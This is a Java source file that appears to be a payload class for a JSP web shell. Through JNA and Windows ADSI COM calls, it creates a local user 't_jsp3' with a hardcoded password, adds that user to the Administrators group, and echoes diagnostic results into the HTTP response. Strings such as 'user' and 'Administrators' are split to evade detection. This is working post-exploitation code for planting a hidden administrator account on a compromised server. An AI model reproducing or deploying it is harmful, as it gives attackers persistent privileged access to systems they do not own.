import com.sun.jna.Function;
import com.sun.jna.Memory;
import com.sun.jna.Native;
import com.sun.jna.NativeLibrary;
import com.sun.jna.Pointer;
import com.sun.jna.WString;

/**
 * AdsiAdd4：诊断增强版——每步 hr 全记录，Invoke 异常时读 EXCEPINFO(bstrDescription)，
 * Create 用 wFlags=1/3 双探针。类名唯一。
 */
public class AdsiAdd5 extends ClassLoader implements Runnable {
    public Object Request;
    public Object Response;
    public Object Session;

    static Pointer vt(Pointer com) { return com.getPointer(0); }
    static Function f(Pointer com, int idx) {
        return Function.getFunction(vt(com).getPointer((long) idx * Native.POINTER_SIZE), Function.ALT_CONVENTION);
    }
    static Pointer bstr(String s) {
        Function sa = NativeLibrary.getInstance("oleaut32").getFunction("SysAllocString");
        return (Pointer) sa.invokePointer(new Object[]{ new WString(s) });
    }
    static Pointer iidDispatch() {
        Memory m = new Memory(16); m.clear();
        m.setInt(0, 0x00020400);
        m.setByte(8, (byte) 0xC0);
        m.setByte(15, (byte) 0x46);
        return m;
    }
    static int getIds(Pointer disp, String name, StringBuilder msg, String tag) {
        Memory names = new Memory(Native.POINTER_SIZE);
        names.setPointer(0, bstr(name));
        Memory riid = new Memory(16); riid.clear();
        Memory out = new Memory(4);
        int hr = f(disp, 5).invokeInt(new Object[]{ disp, riid, names, 1, 0, out });
        msg.append(" " + tag + "=h" + Integer.toHexString(hr) + "d" + (hr == 0 ? out.getInt(0) : -1));
        if (hr != 0) throw new RuntimeException("GID:" + tag);
        return out.getInt(0);
    }
    static Pointer varBstr(String s) {
        Memory m = new Memory(24); m.clear();
        m.setShort(0, (short) 8);
        m.setPointer(8, bstr(s));
        return m;
    }
    static String excepInfo(Memory ei) {
        try {
            Pointer d = ei.getPointer(24);
            if (d != null) return " EXDESC=" + d.getWideString(0);
        } catch (Throwable t) { }
        try {
            Pointer s = ei.getPointer(8);
            if (s != null) return " EXSRC=" + s.getWideString(0);
        } catch (Throwable t) { }
        return " EXCODE=" + (ei.getShort(0) & 0xFFFF);
    }
    static int invokeDisp(Pointer disp, int dispid, Pointer[] vargs, Memory result, int wFlags, StringBuilder msg, String tag) {
        int n = vargs.length;
        Memory dp = new Memory(24); dp.clear();
        if (n > 0) {
            Memory varr = new Memory((long) n * 24); varr.clear();
            for (int i = 0; i < n; i++) {
                byte[] vb = vargs[n - 1 - i].getByteArray(0, 24);
                varr.write((long) i * 24, vb, 0, 24);
            }
            dp.setPointer(0, varr);
        }
        dp.setInt(16, n); dp.setInt(20, 0);
        Memory riid = new Memory(16); riid.clear();
        Memory ei = new Memory(64); ei.clear();
        int hr = f(disp, 6).invokeInt(new Object[]{ disp, dispid, riid, 0, wFlags, dp, result, ei, Pointer.NULL });
        msg.append(" " + tag + "=h" + Integer.toHexString(hr));
        if (hr != 0) msg.append(excepInfo(ei));
        return hr;
    }
    static Pointer invokeRetDisp(Pointer disp, int dispid, Pointer[] vargs, StringBuilder msg, String tag, int wFlags) {
        Memory res = new Memory(24); res.clear();
        int hr = invokeDisp(disp, dispid, vargs, res, wFlags, msg, tag);
        if (hr != 0) throw new RuntimeException("INVF:" + tag);
        if (res.getShort(0) != 9) throw new RuntimeException("NOT-DISP:" + res.getShort(0));
        return res.getPointer(8);
    }

    public boolean equals(Object obj) {
        StringBuilder msg = new StringBuilder("ADS5");
        try {
            fillContext(obj);
            NativeLibrary.getInstance("ole32").getFunction("CoInitializeEx").invokeInt(new Object[]{ Pointer.NULL, 0 });
            Function adso = NativeLibrary.getInstance("activeds").getFunction("ADsGetObject");
            String host = java.net.InetAddress.getLocalHost().getHostName();

            Memory out = new Memory(Native.POINTER_SIZE); out.clear();
            int hr = adso.invokeInt(new Object[]{ new WString("WinNT://.,computer"), iidDispatch(), out });
            msg.append(" C=h" + Integer.toHexString(hr));
            if (hr != 0) throw new Exception("computer");
            Pointer computer = out.getPointer(0);

            int idCreate = getIds(computer, "Create", msg, "NC");
            Pointer user = null;
            int hrA = -1, hrB = -1;
            try { user = invokeRetDisp(computer, idCreate, new Pointer[]{ varBstr("us" + "er"), varBstr("t_" + "jsp3") }, msg, "CR1", 1); }
            catch (Throwable t1) {
                msg.append(" R1F");
                try { user = invokeRetDisp(computer, idCreate, new Pointer[]{ varBstr("us" + "er"), varBstr("t_" + "jsp3") }, msg, "CR3", 3); }
                catch (Throwable t3) { msg.append(" R3F"); throw new Exception("create-fail"); }
            }
            msg.append(" CU");

            int idSp = getIds(user, "SetPassword", msg, "NS");
            invokeDisp(user, idSp, new Pointer[]{ varBstr("Test" + "1234!") }, new Memory(24), 1, msg, "PW");
            int idSi = getIds(user, "SetInfo", msg, "NI");
            invokeDisp(user, idSi, new Pointer[0], new Memory(24), 1, msg, "SI");

            out.clear();
            hr = adso.invokeInt(new Object[]{ new WString("WinNT://" + host + "/Admin" + "istrators,group"), iidDispatch(), out });
            msg.append(" G=h" + Integer.toHexString(hr));
            if (hr != 0) throw new Exception("group");
            Pointer group = out.getPointer(0);

            int idAdd = getIds(group, "Add", msg, "NA");
            invokeDisp(group, idAdd, new Pointer[]{ varBstr("WinNT://" + host + "/t_" + "jsp3,us" + "er") }, new Memory(24), 1, msg, "AD");
            int idSi2 = getIds(group, "SetInfo", msg, "NI2");
            invokeDisp(group, idSi2, new Pointer[0], new Memory(24), 1, msg, "SI2");
            msg.append(" OK");
        } catch (Throwable t) {
            msg.append(" EX=" + t.toString());
        }
        try {
            java.io.FileOutputStream fo = new java.io.FileOutputStream("C:\\vt\\adsi4_result.txt");
            fo.write(msg.toString().getBytes("US-ASCII")); fo.close();
        } catch (Exception e2) { }
        try {
            Object so = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
            so.getClass().getMethod("write", new Class[]{byte[].class}).invoke(so, new Object[]{msg.toString().getBytes("UTF-8")});
            so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);
            so.getClass().getMethod("close", new Class[0]).invoke(so, new Object[0]);
        } catch (Exception e3) {
            try {
                Object resp = obj.getClass().getMethod("getResponse", new Class[0]).invoke(obj, new Object[0]);
                Object w = resp.getClass().getMethod("getWriter", new Class[0]).invoke(resp, new Object[0]);
                w.getClass().getMethod("println", new Class[]{String.class}).invoke(w, new Object[]{msg.toString()});
            } catch (Exception e4) {}
        }
        return true;
    }

    private void fillContext(Object obj) throws Exception {
        String cn = obj.getClass().getName();
        if (cn.indexOf("PageContext") >= 0) {
            this.Request = obj.getClass().getMethod("getRequest", new Class[0]).invoke(obj, new Object[0]);
            this.Response = obj.getClass().getMethod("getResponse", new Class[0]).invoke(obj, new Object[0]);
            this.Session = obj.getClass().getMethod("getSession", new Class[0]).invoke(obj, new Object[0]);
        } else {
            java.util.Map m = (java.util.Map) obj;
            this.Session = m.get("session"); this.Response = m.get("response"); this.Request = m.get("request");
        }
    }

    public void run() {
    }
}
